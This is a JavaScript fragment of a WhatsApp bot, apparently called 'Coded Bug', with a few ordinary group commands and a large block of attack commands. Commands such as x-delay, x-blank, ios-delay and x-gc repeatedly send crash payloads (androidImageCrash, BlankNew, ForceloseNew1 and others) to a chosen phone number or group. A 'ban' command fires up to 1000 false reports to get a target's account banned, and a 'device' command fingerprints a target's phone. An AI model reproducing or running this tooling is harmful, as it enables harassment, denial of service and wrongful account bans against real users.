                const target = msg.message?.extendedTextMessage?.contextInfo?.participant || msg.mentionedJid?.[0]
                if (!target) return await daddyshy.sendMessage(from, { text: "❌ Mention or reply to a user." }, { quoted: msg })

                try {
                    await daddyshy.groupParticipantsUpdate(from, [target], "remove")
                    await daddyshy.sendMessage(from, { text: `✅ @${target.split("@")[0]} kicked.`, mentions: [target] }, { quoted: msg })
                } catch (e) {
                    await daddyshy.sendMessage(from, { text: `❌ Failed: ${e.message}` }, { quoted: msg })
                }
            }
            break

            case "tagall": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                if (!isAdmin) return await daddyshy.sendMessage(from, { text: "❌ Admin only." }, { quoted: msg })

                const mentions = groupMembers.map(p => p.id)
                const text = args.join(" ") || "📢 Attention everyone"
                await daddyshy.sendMessage(from, { text: `${text}\n\n` + mentions.map(id => `@${id.split("@")[0]}`).join(" "), mentions }, { quoted: msg })
            }
            break

            // ========================================================
            // GENERAL — UTILITY COMMANDS
            // ========================================================
            case "self":
            case "private": {
                if (!isUserOwner) return await daddyshy.sendMessage(from, { text: "σωηєя σηℓу." }, { quoted: msg })
                isPrivate = true
                await daddyshy.sendMessage(from, { text: "♗ ᴄᴏᴅᴇᴅ ʙᴜɢ ιѕ ησω ση ρяιναтє мσ∂є" }, { quoted: msg })
            }
            break

            case "public": {
                if (!isUserOwner) return await daddyshy.sendMessage(from, { text: "♗ σωηєя σηℓу." }, { quoted: msg })
                isPrivate = false
                await daddyshy.sendMessage(from, { text: "♗ ᴄᴏᴅᴇᴅ ʙᴜɢ ιѕ ησω ση ρυвℓι¢ мσ∂є" }, { quoted: msg })
            }
            break

            case "check": {
                const text = body.split(" ").slice(1).join(" ").trim()
                if (!isUserOwner) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ ᴏɴʟʏ.." }, { quoted: msg })
                if (!text) return await daddyshy.sendMessage(from, { text: "ᴇxᴀᴍᴘʟᴇ: .ᴄʜᴇᴄᴋ 234xxxxxxxxxx" }, { quoted: msg })

                let number = text.replace(/[^0-9]/g, '') + "@s.whatsapp.net"
                try {
                    let res = await daddyshy.onWhatsApp(number)
                    if (res && res.length > 0) {
                        await daddyshy.sendMessage(from, { text: "ɴᴜᴍʙᴇʀ ɪꜱ ꜱᴛɪʟʟ ꜱᴛʀᴏɴɢ & ʜᴇᴀʟᴛʜʏ" }, { quoted: msg })
                    } else {
                        await daddyshy.sendMessage(from, { text: "ɴᴜᴍʙᴇʀ ɪꜱ ʙᴀɴɴᴇᴅ..." }, { quoted: msg })
                    }
                } catch (err) {
                    await daddyshy.sendMessage(from, { text: "ᴇʀʀᴏʀ ᴄʜᴇᴄᴋɪɴɢ ɴᴜᴍʙᴇʀ" }, { quoted: msg })
                }
            }
            break

            case "sudo": {
                const text = body.split(" ").slice(1).join(" ").trim()
                if (!isUserOwner) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ ᴏɴʟʏ" }, { quoted: msg })
                if (!text) return await daddyshy.sendMessage(from, { text: "ᴇxᴀᴍᴘʟᴇ: .ꜱᴜᴅᴏ 234xxxxxxxxxx" }, { quoted: msg })

                const num = text.replace(/[^0-9]/g, '')
                if (sudoNumbers.includes(num)) return await daddyshy.sendMessage(from, { text: "ɴᴜᴍʙᴇʀ ɪꜱ ᴀʟʀᴇᴀᴅʏ ꜱᴜᴅᴏ" }, { quoted: msg })

                sudoNumbers.push(num)
                fs.writeFileSync(sudoPath, JSON.stringify(sudoNumbers, null, 2))
                await daddyshy.sendMessage(from, { text: `${num} ᴀᴅᴅᴇᴅ ᴀꜱ ꜱᴜᴅᴏ` }, { quoted: msg })
            }
            break

            case "delsudo": {
                const text = body.split(" ").slice(1).join(" ").trim()
                if (!isUserOwner) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ ᴏɴʟʏ.." }, { quoted: msg })
                if (!text) return await daddyshy.sendMessage(from, { text: "ᴇxᴀᴍᴘʟᴇ: .ᴅᴇʟꜱᴜᴅᴏ 234xxxxxxxxxx" }, { quoted: msg })

                const num = text.replace(/[^0-9]/g, '')
                if (!sudoNumbers.includes(num)) return await daddyshy.sendMessage(from, { text: "ɴᴜᴍʙᴇʀ ɪꜱ ɴᴏᴛ ꜱᴜᴅᴏ" }, { quoted: msg })

                sudoNumbers = sudoNumbers.filter(n => n !== num)
                fs.writeFileSync(sudoPath, JSON.stringify(sudoNumbers, null, 2))
                await daddyshy.sendMessage(from, { text: `${num} ʀᴇᴍᴏᴠᴇᴅ ꜰʀᴏᴍ ꜱᴜᴅᴏ` }, { quoted: msg })
            }
            break

            case "ping": {
                const start = Date.now()
                const sentMsg = await daddyshy.sendMessage(from, { text: "♗ ριηgιηg........" }, { quoted: msg })
                const speed = Date.now() - start
                const uptime = process.uptime()
                const hours = Math.floor(uptime / 3600)
                const minutes = Math.floor((uptime % 3600) / 60)
                const seconds = Math.floor(uptime % 60)
                const runtimeText = `${hours}h ${minutes}m ${seconds}s`
                await daddyshy.sendMessage(from, { text: `♗ ᴄᴏᴅᴇᴅ ʙᴜɢ ѕρєє∂: ${speed} мѕ\n♗ ᴄᴏᴅᴇᴅ ʙᴜɢ нαѕ вєєη α¢тινє ƒσя. : ${runtimeText}`, edit: sentMsg.key }, { quoted: msg })
            }
            break

            case "device": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "σωηєя σηℓу.." }, { quoted: msg })

                const ctx = msg.message?.extendedTextMessage?.contextInfo
                if (!ctx || !ctx.stanzaId || !ctx.participant) return await daddyshy.sendMessage(from, { text: "ʀᴇᴘʟʏ ᴛᴏ ᴛᴀʀɢᴇᴛ'ꜱ ʀᴇᴄᴇɴᴛ ᴍᴇꜱꜱᴀɢᴇ" }, { quoted: msg })

                const quotedId = ctx.stanzaId
                const userJid = ctx.participant
                let device = `ɪᴘʜᴏɴᴇ`
                if (quotedId.startsWith("3EB0")) device = "ᴡᴇʙ"
                else if (quotedId.startsWith("BAE5")) device = `ᴀɴᴅʀᴏɪᴅ`
                else if (quotedId.startsWith("BAE9")) device = `ɪᴘʜᴏɴᴇ`
                else if (quotedId.length > 21) device = `ᴀɴᴅʀᴏɪᴅ`

                await daddyshy.sendMessage(from, { text: `ᴅᴀ ᴛᴀɢʀɢᴇᴛ ɪꜱ ᴜꜱɪɴɢ..${device}`, mentions: [userJid] }, { quoted: msg })
            }
            break

            case "get-id": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ ᴏɴʟʏ.." }, { quoted: msg })

                if (!args[0]) {
                    if (!from.endsWith("@g.us")) {
                        return daddyshy.sendMessage(from, { text: `♗ ᴇxᴀᴍᴘʟᴇ: .ɢᴇᴛɢᴄ-ɪᴅ ɢʀᴏᴜᴘ_ʟɪɴᴋ\n\nᴏʀ ᴊᴜꜱᴛ ᴜꜱᴇ ɪᴛ ᴡʜɪʟᴇ ɪɴ ᴛʜᴇ ɢʀᴏᴜᴘ.` }, { quoted: msg })
                    }
                    return await daddyshy.sendMessage(from, { text: `♗ ɢʀᴏᴜᴘ ɪᴅ: ${from}` }, { quoted: msg })
                } else {
                    const match = args[0].match(/chat\.whatsapp\.com\/([A-Za-z0-9]+)/)
                    if (!match) return daddyshy.sendMessage(from, { text: "♗ ɢʀᴏᴜᴘ ʟɪɴᴋ ɪꜱ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })

                    const inviteCode = match[1]
                    try {
                        const info = await daddyshy.groupGetInviteInfo(inviteCode)
                        return await daddyshy.sendMessage(from, { text: `♗ ɢʀᴏᴜᴘ ɪᴅ : ${info.id}` }, { quoted: msg })
                    } catch (err) {
                        return await daddyshy.sendMessage(from, { text: "♗ ɪ ᴄᴀɴ'ᴛ ꜰᴇᴛᴄʜ ᴛʜᴇ ɢʀᴏᴜᴘ ɪᴅ \nɪ ʜᴀᴠᴇ ɴᴏ ᴀᴄᴄᴇꜱꜱ ᴛᴏ ɪᴛ." }, { quoted: msg })
                    }
                }
            }
            break

            // ========================================================
            // CRASH COMMANDS
            // ========================================================
            case "x-delay": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴇxᴀᴍᴘʟᴇ:\n.x-ᴅᴇʟᴀʏ 234xxx` }, { quoted: msg })

                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })

                const target = targetNumber + "@s.whatsapp.net"
                const teks = ` \`вυgѕ α¢тιναтє∂\`\n\n友 ☇ тαяgєт: \`${targetNumber}\`\n友 ☇ ᴄм∂: \`${command}\`\n友 ☇ ʙᴜɢꜱ ꜱᴇɴᴅɪɴɢ...`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: teks,
                        image: { url: IMG },
                        nativeFlowMessage: { buttons: [{ name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴅᴇᴠ", url: "https://wa.me/0" }) }] }
                    },
                    mentions: [target]
                }, { quoted: msg })

                for (let i = 0; i < 100; i++) {
                    try { await androidImageCrash(daddyshy, target); await sleep(5, "s") } catch (err) { break }
                    console.log(chalk.green(`x-ᴅᴇʟᴀʏ ${i + 1}`))
                }
                await daddyshy.sendMessage(from, { text: `ʙᴜɢꜱ ꜱᴇɴᴛ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ.....` }, { quoted: msg })
            }
            break

            case "x-blank": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴇxᴀᴍᴘʟᴇ:\n.x-ʙʟᴀɴᴋ 234xxx` }, { quoted: msg })

                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })

                const target = targetNumber + "@s.whatsapp.net"
                const teks = ` \`вυgѕ α¢тιναтє∂..\`\n\n友 ☇ тαяgєт: \`${targetNumber}\`\n友 ☇ ¢м∂: \`${command}\`\n友 ☇ вυgѕ ѕєη∂ιηg.....`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: teks,
                        image: { url: IMG },
                        nativeFlowMessage: { buttons: [{ name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴅᴇᴠ", url: "https://wa.me/0" }) }] }
                    },
                    mentions: [target]
                }, { quoted: msg })

                for (let i = 0; i < 20; i++) {
                    try {
                        await BlankNew(daddyshy, target)
                        await sleep(2, "s")
                        await BlankNew1(daddyshy, target)
                        await sleep(2, "s")
                        await ForceloseNew1(daddyshy, target)
                        await sleep(2, "s")
                        console.log(chalk.green(`x-ʙʟᴀɴᴋ ${i + 1}`))
                    } catch (err) { break }
                }
                await daddyshy.sendMessage(from, { text: `✅ ʙʟᴀɴᴋ ꜰᴄ ᴄᴏᴍᴘʟᴇᴛᴇᴅ ᴏɴ ${targetNumber}` }, { quoted: msg })
            }
            break

            case "xtort-ui": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴇxᴀᴍᴘʟᴇ:\n.xᴛᴏʀᴛ-ᴜɪ 234xxx` }, { quoted: msg })

                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })

                const target = targetNumber + "@s.whatsapp.net"
                const teks = `\`ᴄʀᴀꜱʜ ᴜɪ ᴀᴄᴛɪᴠᴀᴛᴇᴅ\`\n\n友 ☇ тαяgєт: ${targetNumber}\n友 ☇ ᴄм∂: \`${command}\`\n友 ☇ вυgѕ ѕєη∂ιηg......`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: teks,
                        image: { url: IMG },
                        nativeFlowMessage: { buttons: [{ name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴅᴇᴠ", url: "https://wa.me/0" }) }] }
                    },
                    mentions: [target]
                }, { quoted: msg })

                for (let i = 0; i < 20; i++) {
                    try { await HoloTheSilent(daddyshy, target); await sleep(2, "s"); console.log(chalk.green(`xᴛᴏʀᴛ-ᴜɪ ${i + 1}`)) } catch (err) { break }
                }
                await daddyshy.sendMessage(from, { text: `ᴄʀᴀꜱʜ ᴜɪ ᴄᴏᴍᴘʟᴇᴛᴇᴅ ᴏɴ ${targetNumber}` }, { quoted: msg })
            }
            break

            case "ios-delay": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴇxᴀᴍᴘʟᴇ:\n.ɪᴏꜱ-ᴅᴇʟᴀʏ 234xxx` }, { quoted: msg })

                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })

                const target = targetNumber + "@s.whatsapp.net"
                const teks = `\`вυgѕ α¢тιναтє∂\`\n\n友 ☇ тαяgєт: \`${targetNumber}\`\n友 ☇ ᴄм∂: \`${command}\`\n友 ☇ вυgѕ ѕєη∂ιηg....`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: teks,
                        image: { url: IMG },
                        nativeFlowMessage: { buttons: [{ name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴅᴇᴠ", url: "https://wa.me/0" }) }] }
                    },
                    mentions: [target]
                }, { quoted: msg })

                for (let i = 0; i < 50; i++) {
                    try { await Invisblev2(daddyshy, target); await sleep(3, "s"); console.log(chalk.green(`ɪᴏꜱ-ᴅᴇʟᴀʏ ${i + 1}`)) } catch (err) { break }
                }
                await daddyshy.sendMessage(from, { text: ` ɪᴏꜱ-ᴅᴇʟᴀʏ ᴄᴏᴍᴘʟᴇᴛᴇᴅ ᴏɴ ${targetNumber}` }, { quoted: msg })
            }
            break

            case "crash-ios": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴇxᴀᴍᴘʟᴇ:\n.ᴄʀᴀꜱʜ-ɪᴏꜱ 234xxx` }, { quoted: msg })

                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })

                const target = targetNumber + "@s.whatsapp.net"
                const teks = `ᴄʀᴀꜱʜ ɪᴏꜱ ᴀᴄᴛɪᴠᴀᴛᴇᴅ\n\nтαяgєт: \`${targetNumber}\`\n¢м∂: \`${command}\`\nвυgѕ ѕєη∂ιηg......`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: teks,
                        image: { url: IMG },
                        nativeFlowMessage: { buttons: [{ name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴅᴇᴠ", url: "https://wa.me/0" }) }] }
                    },
                    mentions: [target]
                }, { quoted: msg })

                try { await androidImageCrash(daddyshy, target); await daddyshy.sendMessage(from, { text: `✅ ᴄʀᴀꜱʜ-ɪᴏꜱ ᴄᴏᴍᴘʟᴇᴛᴇᴅ ᴏɴ ${targetNumber}` }, { quoted: msg }) } catch (err) {}
            }
            break

            case "x-gc": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴇxᴀᴍᴘʟᴇ:\n.x-ɢᴄ <ɢʀᴏᴜᴘɪᴅ>` }, { quoted: msg })

                const groupId = args[0].includes("@g.us") ? args[0] : args[0] + "@g.us"
                try { await daddyshy.groupMetadata(groupId) } catch { return daddyshy.sendMessage(from, { text: "ɢʀᴏᴜᴘ ɪᴅ ɪꜱ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg }) }

                const teks = `ɢʀᴏᴜᴘ ᴄʀᴀꜱʜ ᴀᴄᴛɪᴠᴀᴛᴇᴅ\n\ng¢: \`${groupId}\`\n¢м∂: \`${command}\`\nαттα¢кιηg...`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: teks,
                        image: { url: IMG },
                        nativeFlowMessage: { buttons: [{ name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴅᴇᴠ", url: "https://wa.me/0" }) }] }
                    },
                    mentions: [groupId]
                }, { quoted: msg })

                for (let i = 0; i < 50; i++) {
                    try {
                        await invigccrash(daddyshy, groupId);         await sleep(2, "s")
                        await androidImageCrash(daddyshy, groupId);   await sleep(2, "s")
                        await invisSqL(daddyshy, groupId);            await sleep(2, "s")
                        await HoloTheSilent(daddyshy, groupId);       await sleep(2, "s")
                        await BlankNew(daddyshy, groupId);            await sleep(2, "s")
                        await BlankNew1(daddyshy, groupId);           await sleep(2, "s")
                        await ForceloseNew1(daddyshy, groupId);       await sleep(2, "s")
                    } catch (err) { break }
                    console.log(chalk.green(`x-ɢᴄ ${i + 1}`))
                }
                await daddyshy.sendMessage(from, { text: `✅ ɢʀᴏᴜᴘ ᴄʀᴀꜱʜ ᴄᴏᴍᴘʟᴇᴛᴇᴅ ᴏɴ ${groupId}` }, { quoted: msg })
            }
            break

            // ============================================================
            // BAN COMMAND
            // ============================================================
            case "ban": {
                if (!isUserOwner && !isUserSudo) {
                    return await daddyshy.sendMessage(from, {
                        text: "ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ"
                    }, { quoted: msg });
                }

                if (!args[0]) {
                    return await daddyshy.sendMessage(from, {
                        text: `.ʙᴀɴ 2348012345678 [ᴄᴏᴜɴᴛ]\nᴅᴇꜰᴀᴜʟᴛ: 1000 ʀᴇᴘᴏʀᴛꜱ`
                    }, { quoted: msg });
                }

                const targetNumber = args[0]?.replace(/[^0-9]/g, "");

                if (!targetNumber || targetNumber.length < 10) {
                    return await daddyshy.sendMessage(from, {
                        text: "❌ ɪɴᴠᴀʟɪᴅ: .ʙᴀɴ 2348012345678"
                    }, { quoted: msg });
                }

                const target = targetNumber + "@s.whatsapp.net";
                const count = args[1] ? parseInt(args[1]) : 1000;

                const teks = `ʙᴀɴ ᴀᴄᴛɪᴠᴀᴛᴇᴅ

ᴛᴀʀɢᴇᴛ: \`${targetNumber}\`
ʀᴇᴘᴏʀᴛꜱ: \`${count}\`
ᴍᴏᴅᴇ: ꜱɪʟᴇɴᴛ
ᴍꜱɢꜱ: 0`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: teks,
                        image: { url: "https://files.catbox.moe/2vbtd7.jpg" },
                        nativeFlowMessage: {
                            buttons: [
                                { name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴅᴇᴠ", url: "https://wa.me/0" }) }
                            ]
                        }
                    },
                    mentions: [target]
                }, { quoted: msg });

                const result = await silentBan(daddyshy, target, count);

                const finalTeks = `ꜱɪʟᴇɴᴛ ʙᴀɴ ᴄᴏᴍᴘʟᴇᴛᴇ

ᴛᴀʀɢᴇᴛ: \`${targetNumber}\`
ʀᴇᴘᴏʀᴛꜱ: \`${result.sent}\`
ᴍꜱɢꜱ: 0
ꜱᴛᴀᴛᴜꜱ: 💀 ᴛᴀʀɢᴇᴛ ꜰʟᴀɢɢᴇᴅ`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: finalTeks,
                        image: { url: "https://files.catbox.moe/2vbtd7.jpg" },
                        nativeFlowMessage: {
                            buttons: [
                                { name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴍᴇɴᴜ", url: "https://wa.me/0" }) }
                            ]
                        }
                    }
                }, { quoted: msg });
            }
            break;

            default:
                break;
        }
    } catch (err) {
        console.log(chalk.red("ᴄᴏᴅᴇᴅ ʙᴜɢ ᴇʀʀᴏʀ:"), err)
    }
})
}